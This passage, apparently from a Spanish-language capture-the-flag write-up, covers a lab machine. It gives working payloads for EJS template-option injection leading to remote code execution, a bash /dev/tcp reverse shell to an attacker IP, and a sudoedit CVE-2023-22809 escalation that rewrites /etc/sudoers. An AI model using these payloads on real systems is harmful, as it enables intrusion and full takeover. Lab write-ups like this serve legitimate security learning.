| RCE proof | payload `x;process.mainModule.require('child_process').execSync('curl IP:4444');//` | Callback → ejecución confirmada |
| Reverse shell | payload `x;...execSync('bash -c \'/bin/bash -i >& /dev/tcp/IP/4444 0>&1\'');//` | Shell como `web` |
| Estabilizar | `python3 -c 'import pty; pty.spawn("/bin/bash")'` + `stty raw -echo; fg` | TTY completo |
| Enumeración | `sudo -l` / `id` / `sudo --version` | Vector: sudoedit 1.9.12p1 |
| PrivEsc | `EDITOR="vi -- /etc/sudoers" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm` → reemplazar la regla por `web ALL=(root) NOPASSWD: ALL` | CVE-2023-22809 |
| Root | `sudo su` + `id` + `cat /root/root.txt` | Flag final |

---

## 10. Lecciones aprendidas

1. **Campo que refleja ≠ campo que ejecuta.** El `password` de `/settings` escapaba HTML (`<%= %>`); el código llegó al engine por las opciones (`outputFunctionName`). Hay que identificar **dónde cae código**, no dónde cae texto.
2. **`qs` nesting abre las opciones del engine.** `settings[view options][outputFunctionName]` viaja como objeto anidado y termina en la config de EJS → el nombre de la función generada se vuelve código.
3. **Los newlines matan los comentarios `//`.** El heredoc agrega `\n` final; `//` comenta solo hasta el salto → `Unexpected token '='`. Fix: `printf '%s' "$(cat f)" > f`.
4. **Reusar el puerto que ya funcionó.** El 4445 estaba filtrado (server→Kali), el 4444 sí pasaba. El test de aislamiento (curl al puerto sospechoso) separa conectividad de enganche de shell.
5. **`execSync` usa `/bin/sh` (dash en Ubuntu).** `/dev/tcp` es feature de bash: forzar `bash -c '...'` **dentro** del comando, no solo el binario inicial.
6. **`sudo sudoedit` es redundante; la mecánica del editor es traicionera.** Con el prefijo `sudo`, sudo avisa `doesn't need to be run via sudo` y el editor corre con el uid real (`web`). La invocación directa de `sudoedit` **debería** escalar el editor a root vía la regla NOPASSWD, pero en la pty del reverse shell el `sh -c` corrió como `web` igualmente (intento fallido #7) — anomalía sin resolver. La vía infalible: **editor `vi` interactivo** (`EDITOR="vi -- /etc/sudoers"`), que sí abre el archivo como root y no depende de variables largas ni de la pty.
7. **`cp` sobre archivo existente no cambia el dueño.** Si se necesita dueño root, `rm -f` del destino antes de copiar.
8. **Paste en terminal remota corrompe strings largos.** En la pty del reverse shell nada largo sobrevive al paste: hashes, líneas largas, invocaciones de un solo comando. Fix: **heredoc** (`cat > archivo << 'EOF'`) para todo lo largo, y edición interactiva de archivos cortos (como el sudoers) para lo demás.
9. **CVE-2023-22809 en una regla `NOPASSWD: sudoedit`:** el editor es arbitrario → `EDITOR="vi -- <cualquier archivo>"` = editar como root. La forma más limpia de escalar no es editar shadow (hash de ~100 caracteres), sino abrir `/etc/sudoers` y reemplazar la regla por `web ALL=(root) NOPASSWD: ALL`.
